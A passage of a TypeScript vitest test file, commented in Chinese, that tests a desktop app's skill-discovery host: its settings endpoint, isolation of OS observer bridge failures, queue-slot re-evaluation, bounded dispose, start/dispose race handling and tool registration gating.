    h.os.syncCalls.length = 0
    const activeRes = await callHttp(h, 'PUT', '/huaanwork/settings', { active_model_id: REMOTE_MODEL.id })
    expect(activeRes.status).toBe(200)
    expect(activeRes.body['active_model_id']).toBe(REMOTE_MODEL.id)
    expect(h.os.syncCalls.length).toBe(1)
    expect(reevalSpy).toHaveBeenCalledTimes(1)
    expect(reevalSpy).toHaveBeenCalledWith('settings-changed')

    // allow_network
    reevalSpy.mockClear()
    h.os.syncCalls.length = 0
    const netRes = await callHttp(h, 'PUT', '/huaanwork/settings', { allow_network: true })
    expect(netRes.status).toBe(200)
    expect(netRes.body['allow_network']).toBe(true)
    expect(h.os.syncCalls.length).toBe(1)
    expect(reevalSpy).toHaveBeenCalledTimes(1)
    expect(reevalSpy).toHaveBeenCalledWith('settings-changed')

    // os_observer_disclosure_acked
    reevalSpy.mockClear()
    h.os.syncCalls.length = 0
    const ackRes = await callHttp(h, 'PUT', '/huaanwork/settings', { os_observer_disclosure_acked: true })
    expect(ackRes.status).toBe(200)
    expect(ackRes.body['os_observer_disclosure_acked']).toBe(true)
    expect(h.os.syncCalls).toEqual([{ enabled: true, disclosureAcked: true }])
    expect(reevalSpy).toHaveBeenCalledTimes(1)
    expect(reevalSpy).toHaveBeenCalledWith('settings-changed')
  })

  test('非发现相关键不触发 onSettingsChanged；agents_host/port 校验复用 prev 且保留发现开关状态', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const settingsSpy = vi.spyOn(h.host, 'onSettingsChanged')
    h.os.syncCalls.length = 0

    const themeRes = await callHttp(h, 'PUT', '/huaanwork/settings', { theme: 'dark' })
    expect(themeRes.status).toBe(200)
    expect(settingsSpy).not.toHaveBeenCalled()
    expect(h.os.syncCalls).toEqual([])

    // 非局域网 agents_host 校验 400 且不写盘、不触发联动。
    const badAgents = await callHttp(h, 'PUT', '/huaanwork/settings', { agents_host: 'public.example.com', agents_port: 8080 })
    expect(badAgents.status).toBe(400)
    expect((badAgents.body['error'] as { code?: string } | undefined)?.code).toBe('validation')
    expect(readHuaanworkSettingsSync(h.profileDir).agents_host).toBe('')
    expect(settingsSpy).not.toHaveBeenCalled()

    // 合法局域网 agents_host 合并写入，skill_discovery_enabled 保持 prev 的 false。
    const okAgents = await callHttp(h, 'PUT', '/huaanwork/settings', { agents_host: '192.168.1.99', agents_port: 8080 })
    expect(okAgents.status).toBe(200)
    expect(okAgents.body['agents_host']).toBe('192.168.1.99')
    expect(okAgents.body['skill_discovery_enabled']).toBe(false)
    expect(settingsSpy).not.toHaveBeenCalled()
  })

  test('Host 缺席时 settings.set 仍正常写盘不报错（getSkillDiscoveryHost() 可选链降级）', async () => {
    const h = await makeHarness()
    // 从 afterEach 清理列表移除本 host 的 holder 注销函数不需要：显式 setSkillDiscoveryHost(undefined) 即可，
    // 但 afterEach 中 h.host 仍会被 dispose（安全）。
    setSkillDiscoveryHost(undefined)
    const res = await callHttp(h, 'PUT', '/huaanwork/settings', { skill_discovery_enabled: false })
    expect(res.status).toBe(200)
    expect(res.body['skill_discovery_enabled']).toBe(false)
  })
})

// ============================================================================
// 5b. OS 桥 RPC 异常故障隔离（I-2，规格 §10.6(6)）
// ============================================================================

describe('OS bridge RPC failure isolation', () => {
  test('getOsObserverStatus reject 时 GET /list 仍返回 200、本地暂存候选与降级 osObserverStatus', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    const idA = randomUUID()
    const idB = randomUUID()
    await h.store.putProposal(
      makeRecord(idA, { proposal: { name: 'sd-local-a', description: 'a', whenToUse: 'w', body: 'body-a' } }),
    )
    await h.store.putProposal(
      makeRecord(idB, {
        patternFingerprint: 'fp-other-b',
        proposal: { name: 'sd-local-b', description: 'b', whenToUse: 'w', body: 'body-b' },
      }),
    )
    const beforeFiles = listSnapshot(h.profileDir)

    h.os.getStatusSpy.mockRejectedValue(new Error('native:getOsObserverStatus IPC disconnected'))
    const res = await callHttp(h, 'GET', '/huaanwork/skill-suggestion/list')

    expect(res.status).toBe(200)
    const items = res.body['items'] as Array<{ suggestionId: string }>
    expect(items.map((item) => item.suggestionId).sort()).toEqual([idA, idB].sort())
    expect(res.body['enabled']).toBe(true)
    expect(res.body['suppressedCount']).toBe(0)
    expect(Array.isArray(res.body['activeDraftSessionIds'])).toBe(true)
    expect(res.body['osObserverStatus']).toEqual({ platform: process.platform, state: 'unsupported' })
    // list 仍纯只读不删盘。
    expect(listSnapshot(h.profileDir)).toEqual(beforeFiles)

    // 同步抛错的非标准桥实现同样被隔离。
    h.os.getStatusSpy.mockImplementation(() => {
      throw new Error('sync bridge failure')
    })
    const res2 = await callHttp(h, 'GET', '/huaanwork/skill-suggestion/list')
    expect(res2.status).toBe(200)
    expect((res2.body['items'] as unknown[]).length).toBe(2)
  })

  test('syncOsObserverState reject 时 PUT /settings 仍返回 200、发现设置落盘生效且后续知识库 notifySettingsChanged 执行', async () => {
    const h = await makeHarness({
      settingsPatch: { skill_discovery_enabled: true, os_observer_disclosure_acked: false, allow_network: false },
    })
    const knowledgeNotify = vi.fn()
    disposers.push(setKnowledgeHost({ notifySettingsChanged: knowledgeNotify } as unknown as KnowledgeHost))
    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)
    h.os.syncSpy.mockRejectedValue(new Error('native:syncOsObserverState RPC timeout'))

    // 开启态修改共享键 models + allow_network：同时触发 onSettingsChanged 与知识库 notifySettingsChanged。
    const res = await callHttp(h, 'PUT', '/huaanwork/settings', {
      skill_discovery_enabled: true,
      allow_network: true,
      models: [LAN_MODEL, REMOTE_MODEL],
    })
    expect(res.status).toBe(200)
    expect(res.body['skill_discovery_enabled']).toBe(true)
    expect(res.body['allow_network']).toBe(true)
    expect(h.os.syncSpy).toHaveBeenCalledWith({ enabled: true, disclosureAcked: false })
    expect(knowledgeNotify).toHaveBeenCalledTimes(1)
    expect(reevalSpy).toHaveBeenCalledWith('settings-changed')
    const diskAfterEnable = readHuaanworkSettingsSync(h.profileDir)
    expect(diskAfterEnable.allow_network).toBe(true)
    expect(diskAfterEnable.models.map((m) => m.id)).toEqual([LAN_MODEL.id, REMOTE_MODEL.id])

    // true→false 关闭沿 + 共享键 allow_network：onDisabled 内 syncOs 拒绝也不得阻断 200 与知识库联动，且不触发重评。
    knowledgeNotify.mockClear()
    reevalSpy.mockClear()
    const disableRes = await callHttp(h, 'PUT', '/huaanwork/settings', {
      skill_discovery_enabled: false,
      allow_network: false,
    })
    expect(disableRes.status).toBe(200)
    expect(disableRes.body['skill_discovery_enabled']).toBe(false)
    expect(disableRes.body['allow_network']).toBe(false)
    expect(readHuaanworkSettingsSync(h.profileDir).skill_discovery_enabled).toBe(false)
    expect(knowledgeNotify).toHaveBeenCalledTimes(1)
    expect(h.os.syncSpy).toHaveBeenLastCalledWith({ enabled: false, disclosureAcked: false })
    expect(reevalSpy).not.toHaveBeenCalledWith('settings-changed')

    // 直接调用 onDisabled 同样尽力而为不向外抛错。
    await expect(h.host.onDisabled()).resolves.toBeUndefined()
  })

  test('syncOsObserverState reject 时 ack-os-disclosure 已落盘不误报失败：双 RPC 均不可用返回 unsupported', async () => {
    const h = await makeHarness({
      settingsPatch: { skill_discovery_enabled: true, os_observer_disclosure_acked: false, theme: 'dark' },
    })
    h.os.syncSpy.mockRejectedValue(new Error('Main process unavailable'))
    h.os.getStatusSpy.mockRejectedValue(new Error('Main process unavailable'))

    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/ack-os-disclosure', {})
    expect(res.status).toBe(200)
    expect(res.body['ok']).toBe(true)
    expect(res.body['osObserverStatus']).toEqual({ platform: process.platform, state: 'unsupported' })

    const onDisk = readHuaanworkSettingsSync(h.profileDir)
    expect(onDisk.os_observer_disclosure_acked).toBe(true)
    expect(onDisk.skill_discovery_enabled).toBe(true)
    expect(onDisk.theme).toBe('dark')
    expect(h.os.syncSpy).toHaveBeenCalledWith({ enabled: true, disclosureAcked: true })
  })

  test('R2(I5): 仅 syncOsObserverState reject 时回读 getOsObserverStatus 返回真实状态而非误报 unsupported', async () => {
    const h = await makeHarness({
      settingsPatch: { skill_discovery_enabled: true, os_observer_disclosure_acked: false },
    })
    h.os.syncSpy.mockRejectedValue(new Error('stop timeout'))
    h.os.getStatusSpy.mockResolvedValue({
      platform: 'darwin',
      state: 'permission-required',
      detail: '需要辅助功能权限',
    })

    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/ack-os-disclosure', {})
    expect(res.status).toBe(200)
    expect(res.body['ok']).toBe(true)
    expect(res.body['osObserverStatus']).toEqual({
      platform: 'darwin',
      state: 'permission-required',
      detail: '需要辅助功能权限',
    })
    expect(h.os.getStatusSpy).toHaveBeenCalled()
  })

  test('真实 writeDisclosureAcked 落盘失败仍如实报错（不吞持久化错误）', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true, os_observer_disclosure_acked: false } })
    // 把 profileDir 下的设置路径用同名目录占位，使 writeHuaanworkSettings 真实写盘失败（EISDIR）。
    const settingsFile = join(h.profileDir, 'huaanwork-settings.json')
    rmSync(settingsFile, { force: true })
    mkdirSync(settingsFile, { recursive: true })
    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/ack-os-disclosure', {})
    expect(res.status).toBeGreaterThanOrEqual(400)
    expect(res.body['ok']).not.toBe(true)
    expect(h.os.syncSpy).not.toHaveBeenCalled()
  })
})

// ============================================================================
// 6. queue-slot-freed 真实重评、OS 订阅与 dispose 有界收尾
// ============================================================================

describe('host lifecycle, queue-slot reevaluation and bounded dispose', () => {
  test('start() 清除过期项、加载索引、订阅 OS 批次并同步状态；队列满时 start 不烧配额，dismiss 释放槽位后真实重评入队', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true, allow_network: false } })
    await seedThreeSessionObservations(h, 'cluster-queue-slot-e2e')

    const expiredId = randomUUID()
    await h.store.putProposal(makeRecord(expiredId, { expiresAt: new Date(Date.now() - 1000).toISOString() }))

    // 填满 10 条 pending（patternFingerprint 均与 cluster-queue-slot-e2e 不同）。
    for (let i = 0; i < 10; i += 1) {
      await h.store.putProposal(
        makeRecord(randomUUID(), {
          patternFingerprint: `fp-filler-${i}`,
          proposal: { name: `sd-filler-${i}`, description: 'filler', whenToUse: 'w', body: 'b' },
        }),
      )
    }

    const osBatchSpy = vi.spyOn(h.host.collector, 'onOsActivityBatch')
    await h.host.start()
    // 给异步 startup 重评充足结算窗口（队列满应全部跳过，绝不 createAgent）。
    await new Promise((resolve) => setTimeout(resolve, 50))
    expect(h.agentBridge.optionsSeen.length).toBe(0)
    expect(existsSync(itemPath(h.profileDir, expiredId))).toBe(false) // start 清理过期项（区别于纯只读 list）
    expect(h.os.syncCalls.some((c) => c.enabled)).toBe(true)
    expect(h.os.subscribeSpy).toHaveBeenCalledTimes(1)
    expect(h.os.activeListenerCount()).toBe(1)

    // OS 批次进入 collector。
    const batch: OsActivityBatch = {
      batchId: 'batch-1',
      sentAt: Date.now(),
      events: [{ timestamp: Date.now(), appId: 'com.apple.TextEdit', windowTitle: 'notes', action: 'os:save' }],
    }
    h.os.pushBatch(batch)
    expect(osBatchSpy).toHaveBeenCalledWith(batch)

    // dismiss 释放一个 pending 槽位 → queue-slot-freed 重评命中已达标簇 → 触发假 createAgent + followup。
    const fillers = await h.store.listPending()
    const victim = fillers.items[0]
    expect(victim).toBeDefined()
    const dismissed = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/dismiss', { suggestionId: victim!.suggestionId })
    expect(dismissed.status).toBe(200)
    expect(dismissed.body).toEqual({ ok: true, removed: true })

    await vi.waitFor(() => expect(h.agentBridge.optionsSeen.length).toBe(1), { timeout: 2_000 })
    await vi.waitFor(() => expect(h.agentBridge.followupSpy).toHaveBeenCalledTimes(1), { timeout: 2_000 })
    expect(h.agentBridge.optionsSeen[0]?.sessionId).toBe(SKILL_DISCOVERY_SESSION_ID)

    // dispose 退订 OS 监听并停止观察进程订阅。
    await h.host.dispose()
    expect(h.os.unsubscribeSpy).toHaveBeenCalledTimes(1)
    expect(h.os.activeListenerCount()).toBe(0)
    osBatchSpy.mockClear()
    h.os.pushBatch(batch)
    expect(osBatchSpy).not.toHaveBeenCalled()
  })

  test('accept 释放 pending 槽位后触发真实 queue-slot-freed 重评（队列满→<10）', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    await seedThreeSessionObservations(h, 'cluster-accept-slot')
    for (let i = 0; i < 10; i += 1) {
      await h.store.putProposal(
        makeRecord(randomUUID(), {
          patternFingerprint: `fp-acc-filler-${i}`,
          proposal: { name: `sd-acc-filler-${i}`, description: 'filler', whenToUse: 'w', body: 'b' },
        }),
      )
    }
    await h.host.start()
    await new Promise((resolve) => setTimeout(resolve, 40))
    expect(h.agentBridge.optionsSeen.length).toBe(0)

    const listed = await h.store.listPending()
    const target = listed.items[0]
    expect(target).toBeDefined()
    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: target!.suggestionId })
    expect(res.status).toBe(200)
    expect(res.body['ok']).toBe(true)
    expect(existsSync(join(h.profileDir, 'skills', target!.proposal.name, 'SKILL.md'))).toBe(true)

    await vi.waitFor(() => expect(h.agentBridge.optionsSeen.length).toBe(1), { timeout: 2_000 })
  })

  test('onDisabled 直接调用：取消在途槽并同步 OS 停止状态', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    await seedThreeSessionObservations(h, 'cluster-direct-disable')
    await h.host.start()
    await vi.waitFor(() => expect(h.agentBridge.followupSpy).toHaveBeenCalledTimes(1), { timeout: 2_000 })
    h.os.syncCalls.length = 0

    await h.host.onDisabled()
    expect(h.agentBridge.cancelSpy).toHaveBeenCalledWith({ kind: 'hook', reason: 'skill-discovery-disabled' })
    expect(h.os.syncCalls.at(-1)?.enabled).toBe(true) // 设置仍为 true 时 syncOs 如实传 readSettings().enabled
    await vi.waitFor(() => expect(h.releaseSlotSpy).toHaveBeenCalledWith(SKILL_DISCOVERY_SESSION_ID), { timeout: 2_000 })
  })

  test('dispose 在 100 ms 有界预算内先 flush 再 dispose indexStore，脏轨迹不丢失', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    h.host.collector.onTurnStart({
      sessionId: 'sess-flush-test',
      rawText: '读取本地周报模板并生成 Markdown 汇总报告，包含明确的表格与步骤约束',
      turnAnchorId: 'anchor-flush-1',
    })
    h.host.collector.handleTurnActivity({
      kind: 'tool/start',
      sessionId: 'sess-flush-test',
      toolName: 'read',
      arguments: { path: '/tmp/template.md' },
      isChild: false,
      timestamp: Date.now(),
    })
    h.host.collector.handleTurnActivity({
      kind: 'tool/start',
      sessionId: 'sess-flush-test',
      toolName: 'write',
      arguments: { path: '/tmp/out.md' },
      isChild: false,
      timestamp: Date.now() + 1,
    })
    h.host.collector.handleTurnActivity({
      kind: 'turn/end',
      sessionId: 'sess-flush-test',
      reasonKind: 'completed',
      isChild: false,
      timestamp: Date.now() + 2,
    })

    const obsFile = join(h.profileDir, 'skill-discovery', 'observations.json')
    expect(existsSync(obsFile)).toBe(false) // 2s 防抖尚未触发，数据仍是脏的

    const startedAt = Date.now()
    await h.host.dispose()
    const elapsed = Date.now() - startedAt
    expect(elapsed).toBeLessThan(1000)
    expect(existsSync(obsFile)).toBe(true)
    const saved = JSON.parse(readFileSync(obsFile, 'utf8')) as { units: Array<{ sessionId: string }> }
    expect(saved.units.map((u) => u.sessionId)).toContain('sess-flush-test')
  })

  test('dispose 中 indexStore.flush() 拒绝时不会中止清理或向外抛错（Task 4 复审裁定）', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    h.host.collector.onTurnStart({
      sessionId: 'sess-flush-fail',
      rawText: '读取本地模板并生成结构化 Markdown 汇总报告与核对清单',
      turnAnchorId: 'anchor-flush-fail',
    })
    for (const [i, toolName] of ['read', 'write'].entries()) {
      h.host.collector.handleTurnActivity({
        kind: 'tool/start',
        sessionId: 'sess-flush-fail',
        toolName,
        arguments: { path: '/tmp/f.md' },
        isChild: false,
        timestamp: Date.now() + i,
      })
    }
    h.host.collector.handleTurnActivity({
      kind: 'turn/end',
      sessionId: 'sess-flush-fail',
      reasonKind: 'completed',
      isChild: false,
      timestamp: Date.now() + 10,
    })

    // 在 storeDir 路径放一个同名普通文件，使 mkdir(storeDir, { recursive:true }) 必抛 EEXIST，从而 flush 真实 reject。
    writeFileSync(join(h.profileDir, 'skill-discovery'), 'blocking-file-not-dir', 'utf8')
    expect(existsSync(join(h.profileDir, 'skill-discovery', 'observations.json'))).toBe(false)

    const startedAt = Date.now()
    await expect(h.host.dispose()).resolves.toBeUndefined()
    expect(Date.now() - startedAt).toBeLessThan(1000)
  })

  test('list 自动对账隐藏已落盘幽灵卡且 stateCorrupt 仅在损坏时出现', async () => {
    const h = await makeHarness()
    const sid = randomUUID()
    await h.store.putProposal(makeRecord(sid))
    await createSkillFromSuggestion(
      h.profileDir,
      { name: 'sd-ghost-skill', description: 'g', content: 'g body' },
      sid,
    )
    const listed = await h.host.list(h.profileDir)
    expect(listed.items).toEqual([])
    expect(listed.enabled).toBe(true)
    expect(listed.stateCorrupt).toBeUndefined()
  })

  test('I-1 慢 I/O 交错：dispose() 发生在 purgeExpiredItems 挂起期间时，start 恢复后不订阅 OS、不同步 OS、不重评', async () => {
    const originalCreateStore = suggestionStoreModule.createSkillSuggestionStore
    const purgeGate = deferredVoid()
    const purgeRealDone = deferredVoid()
    let indexLoadCalls = 0
    const originalCreateIndex = indexStoreModule.createDiscoveryIndexStore

    vi.spyOn(suggestionStoreModule, 'createSkillSuggestionStore').mockImplementation((opts) => {
      const real = originalCreateStore(opts)
      return {
        ...real,
        async purgeExpiredItems(): Promise<number> {
          const count = await real.purgeExpiredItems()
          purgeRealDone.resolve()
          await purgeGate.promise
          return count
        },
      }
    })
    vi.spyOn(indexStoreModule, 'createDiscoveryIndexStore').mockImplementation((opts) => {
      const real = originalCreateIndex(opts)
      return {
        ...real,
        async load(): Promise<void> {
          indexLoadCalls += 1
          return real.load()
        },
      }
    })

    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)

    const startPromise = h.host.start()
    await purgeRealDone.promise
    expect(h.os.subscribeSpy).not.toHaveBeenCalled()

    // 在 start() 仍挂起于第一个磁盘 await 时完整退场。
    await h.host.dispose()
    expect(h.os.unsubscribeSpy).not.toHaveBeenCalled()

    // 慢 I/O 此时才返回：start() 恢复后必须立即退出。
    purgeGate.resolve()
    await expect(startPromise).resolves.toBeUndefined()

    expect(indexLoadCalls).toBe(0)
    expect(h.os.subscribeSpy).not.toHaveBeenCalled()
    expect(h.os.unsubscribeSpy).not.toHaveBeenCalled()
    expect(h.os.activeListenerCount()).toBe(0)
    expect(h.os.syncCalls).toEqual([])
    expect(h.os.syncSpy).not.toHaveBeenCalled()
    expect(reevalSpy).not.toHaveBeenCalled()
  })

  test('I-1 慢 I/O 交错：dispose() 发生在 indexStore.load 挂起期间时，start 恢复后不订阅 OS 且不再同步 OS', async () => {
    const originalCreateIndex = indexStoreModule.createDiscoveryIndexStore
    const loadGate = deferredVoid()
    const loadRealDone = deferredVoid()

    vi.spyOn(indexStoreModule, 'createDiscoveryIndexStore').mockImplementation((opts) => {
      const real = originalCreateIndex(opts)
      return {
        ...real,
        async load(): Promise<void> {
          await real.load()
          loadRealDone.resolve()
          await loadGate.promise
        },
      }
    })

    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)

    const startPromise = h.host.start()
    await loadRealDone.promise
    expect(h.os.subscribeSpy).not.toHaveBeenCalled()

    await h.host.dispose()
    loadGate.resolve()
    await expect(startPromise).resolves.toBeUndefined()

    expect(h.os.subscribeSpy).not.toHaveBeenCalled()
    expect(h.os.unsubscribeSpy).not.toHaveBeenCalled()
    expect(h.os.activeListenerCount()).toBe(0)
    expect(h.os.syncCalls).toEqual([])
    expect(h.os.syncSpy).not.toHaveBeenCalled()
    expect(reevalSpy).not.toHaveBeenCalled()

    // dispose 已完成后再次 start() 同样直接 no-op。
    await h.host.start()
    expect(h.os.subscribeSpy).not.toHaveBeenCalled()
    expect(h.os.syncSpy).not.toHaveBeenCalled()
  })

  test('I-1 订阅重入竞态：subscribeOsActivity 内部同步触发 dispose() 时，刚建立的订阅被立即退订且不再 syncOs', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)
    const osBatchSpy = vi.spyOn(h.host.collector, 'onOsActivityBatch')
    const originalSubscribe = h.os.subscribeSpy.getMockImplementation() as (
      listener: (batch: OsActivityBatch) => void,
    ) => () => void

    h.os.subscribeSpy.mockImplementation((listener: (batch: OsActivityBatch) => void) => {
      const unsubscribe = originalSubscribe(listener)
      // 模拟订阅建立过程中同步重入退场：此时 unsubscribeOsActivity 外层变量尚未赋值。
      void h.host.dispose()
      return unsubscribe
    })

    await expect(h.host.start()).resolves.toBeUndefined()
    // 并发/重复 dispose 幂等且等待同一轮清理完成。
    await Promise.all([h.host.dispose(), h.host.dispose()])

    expect(h.os.subscribeSpy).toHaveBeenCalledTimes(1)
    expect(h.os.unsubscribeSpy).toHaveBeenCalledTimes(1)
    expect(h.os.activeListenerCount()).toBe(0)
    expect(h.os.syncCalls).toEqual([])
    expect(h.os.syncSpy).not.toHaveBeenCalled()
    expect(reevalSpy).not.toHaveBeenCalledWith('startup')

    h.os.pushBatch({
      batchId: 'post-dispose-batch',
      sentAt: Date.now(),
      events: [{ timestamp: Date.now(), appId: 'com.apple.TextEdit', windowTitle: 'n', action: 'os:save' }],
    })
    expect(osBatchSpy).not.toHaveBeenCalled()
  })

  test('I-1 慢 OS RPC 交错：dispose() 发生在 start() 的 syncOs 挂起期间时，订阅由 dispose 回收且不再触发 startup 重评', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    const reevalSpy = vi.spyOn(h.host.collector, 'triggerReevaluation').mockResolvedValue(undefined)
    const syncGate = deferredVoid()
    const syncEntered = deferredVoid()

    h.os.syncSpy.mockImplementation(async () => {
      syncEntered.resolve()
      await syncGate.promise
      return { platform: 'darwin', state: 'disabled' }
    })

    const startPromise = h.host.start()
    await syncEntered.promise
    // 订阅已建立，start() 正等待慢 syncOs RPC。
    expect(h.os.subscribeSpy).toHaveBeenCalledTimes(1)
    expect(h.os.activeListenerCount()).toBe(1)

    await h.host.dispose()
    expect(h.os.unsubscribeSpy).toHaveBeenCalledTimes(1)
    expect(h.os.activeListenerCount()).toBe(0)

    syncGate.resolve()
    await expect(startPromise).resolves.toBeUndefined()

    expect(h.os.unsubscribeSpy).toHaveBeenCalledTimes(1)
    expect(h.os.activeListenerCount()).toBe(0)
    expect(reevalSpy).not.toHaveBeenCalledWith('startup')
    expect(reevalSpy).not.toHaveBeenCalled()
  })

  test('I-1 真实 index.ts 装配交错：fire-and-forget start() 挂起于慢 load 时 ctx.fiber.dispose() 退场，恢复后零订阅零同步', async () => {
    const originalCreateIndex = indexStoreModule.createDiscoveryIndexStore
    const loadGate = deferredVoid()
    const loadRealDone = deferredVoid()
    vi.spyOn(indexStoreModule, 'createDiscoveryIndexStore').mockImplementation((opts) => {
      const real = originalCreateIndex(opts)
      return {
        ...real,
        async load(): Promise<void> {
          await real.load()
          loadRealDone.resolve()
          await loadGate.promise
        },
      }
    })

    const rootDir = mkdtempSync(join(tmpdir(), 'hw-sd-index-race-'))
    tmpRoots.push(rootDir)
    const profileDir = join(rootDir, 'profile')
    const dshHome = join(rootDir, 'home')
    mkdirSync(profileDir, { recursive: true })
    mkdirSync(dshHome, { recursive: true })
    writeFileSync(
      join(profileDir, 'huaanwork-settings.json'),
      `${JSON.stringify(mergeSettings(emptySettings(), { skill_discovery_enabled: true }), null, 2)}\n`,
      'utf8',
    )

    const os = makeFakeOsBridge({ platform: 'darwin', state: 'active' })
    const desktopRuntime = {
      requestConfirmedRestart: async () => true,
      subscribeOsActivity: os.runtime.subscribeOsActivity?.bind(os.runtime),
      getOsObserverStatus: os.runtime.getOsObserverStatus?.bind(os.runtime),
      syncOsObserverState: os.runtime.syncOsObserverState?.bind(os.runtime),
      openOsPermissionSettings: os.runtime.openOsPermissionSettings?.bind(os.runtime),
    }

    const ctx = new Context()
    ctx.provide('webServer', { port: 0, register: () => () => {}, registerUpgrade: () => () => {} } as never)
    ctx.provide('desktopRuntime', desktopRuntime as never)
    await applyHuaanworkHost(ctx, {
      dshHome,
      profileDir,
      workspaceRoot: join(profileDir, 'workspace'),
      automationScheduler: { disabled: true },
    })

    await loadRealDone.promise
    await ctx.fiber.dispose()
    expect(getSkillDiscoveryHost()).toBeUndefined()

    loadGate.resolve()
    // 给微任务与 Promise 链充分结算机会。
    await new Promise((resolve) => setTimeout(resolve, 30))

    expect(os.subscribeSpy).not.toHaveBeenCalled()
    expect(os.unsubscribeSpy).not.toHaveBeenCalled()
    expect(os.activeListenerCount()).toBe(0)
    expect(os.syncCalls).toEqual([])
    expect(os.syncSpy).not.toHaveBeenCalled()
  })
})

// ============================================================================
// 7. index.ts 全量装配（根 effect vs inject:['tools'] 子插件、OS 桥、退场清理）
// ============================================================================

describe('index.ts composition', () => {
  test('根 effect 在无 tools 服务时仍装配发现门面与 OS 桥（注入 ctx.desktopRuntime 而非 AutomationRuntime），fiber dispose 完整退场', async () => {
    const rootDir = mkdtempSync(join(tmpdir(), 'hw-sd-index-root-'))
    tmpRoots.push(rootDir)
    const profileDir = join(rootDir, 'profile')
    const dshHome = join(rootDir, 'home')
    mkdirSync(profileDir, { recursive: true })
    mkdirSync(dshHome, { recursive: true })

    const os = makeFakeOsBridge({ platform: 'darwin', state: 'active' })
    const desktopRuntime = {
      requestConfirmedRestart: async () => true,
      subscribeOsActivity: os.runtime.subscribeOsActivity?.bind(os.runtime),
      getOsObserverStatus: os.runtime.getOsObserverStatus?.bind(os.runtime),
      syncOsObserverState: os.runtime.syncOsObserverState?.bind(os.runtime),
      openOsPermissionSettings: os.runtime.openOsPermissionSettings?.bind(os.runtime),
    }

    const ctx = new Context()
    ctx.provide('webServer', { port: 0, register: () => () => {}, registerUpgrade: () => () => {} } as never)
    ctx.provide('desktopRuntime', desktopRuntime as never)
    await applyHuaanworkHost(ctx, {
      dshHome,
      profileDir,
      workspaceRoot: join(profileDir, 'workspace'),
      automationScheduler: { disabled: true },
    })

    const mounted = getSkillDiscoveryHost()
    expect(mounted).toBeDefined()
    expect(typeof ctx.huaanworkOnTurnActivity).toBe('function')
    await vi.waitFor(() => expect(os.subscribeSpy).toHaveBeenCalledTimes(1), { timeout: 2_000 })
    await vi.waitFor(() => expect(os.syncCalls.length).toBeGreaterThan(0), { timeout: 2_000 })

    const listed = await mounted!.list(profileDir)
    expect(listed.osObserverStatus).toEqual({ platform: 'darwin', state: 'active' })
    // OS 状态来自注入的 osBridge 假实现，而非 local-lan/unsupported 默认；进一步证明未把 AutomationRuntime 当 OS runtime。
    expect(os.getStatusSpy).toHaveBeenCalled()

    await ctx.fiber.dispose()
    expect(getSkillDiscoveryHost()).toBeUndefined()
    expect(ctx.huaanworkOnTurnActivity).toBeUndefined()
    expect(os.unsubscribeSpy).toHaveBeenCalledTimes(1)
  })

  test('inject:["tools"] 子插件注册两个发现工具并走活 getter，effect 退场注销工具', async () => {
    const rootDir = mkdtempSync(join(tmpdir(), 'hw-sd-index-tools-'))
    tmpRoots.push(rootDir)
    const profileDir = join(rootDir, 'profile')
    const dshHome = join(rootDir, 'home')
    mkdirSync(profileDir, { recursive: true })
    mkdirSync(dshHome, { recursive: true })

    type ToolDef = { name: string; execute: (args: Record<string, unknown>, exec: { concludeTurn?: () => void; agent?: unknown }) => Promise<unknown> }
    const registered: ToolDef[] = []
    const ctx = new Context()
    ctx.provide('webServer', { port: 0, register: () => () => {}, registerUpgrade: () => () => {} } as never)
    ctx.provide('desktopRuntime', { requestConfirmedRestart: async () => true } as never)
    ctx.provide('tools', {
      register(def: ToolDef) {
        registered.push(def)
        return () => {
          const idx = registered.indexOf(def)
          if (idx >= 0) registered.splice(idx, 1)
        }
      },
    } as never)

    await applyHuaanworkHost(ctx, {
      dshHome,
      profileDir,
      workspaceRoot: join(profileDir, 'workspace'),
      automationScheduler: { disabled: true },
    })

    await vi.waitFor(
      () => {
        expect(registered.some((t) => t.name === SKILL_DISCOVERY_GET_CLUSTER_TOOL)).toBe(true)
        expect(registered.some((t) => t.name === SKILL_DISCOVERY_EMIT_CANDIDATE_TOOL)).toBe(true)
      },
      { timeout: 3_000 },
    )
    expect(getSkillDiscoveryHost()).toBeDefined()

    // I12-b:执行入口先复核发现槽身份与附件,须携带 discovery agent 且已附件才能进入 toolHost。
    const getClusterTool = registered.find((t) => t.name === SKILL_DISCOVERY_GET_CLUSTER_TOOL)!
    const discoveryExec = { agent: { session: { id: SKILL_DISCOVERY_SESSION_ID } } }
    // 负向:无 agent / 非发现槽 / 发现槽但未附件一律在执行入口拒绝(纵深防御,先于宿主 getter)。
    await expect(getClusterTool.execute({}, {})).rejects.toThrow('skill-discovery-session-required')
    await expect(
      getClusterTool.execute({}, { agent: { session: { id: 'user-session-1' } } }),
    ).rejects.toThrow('skill-discovery-session-required')
    await expect(getClusterTool.execute({}, discoveryExec)).rejects.toThrow('skill-discovery-not-attached')
    // 按 runner 口径附件后,通过活 getter 命中当前发现宿主 toolHost:无活跃簇返回具名簇错误而非「宿主未就绪」。
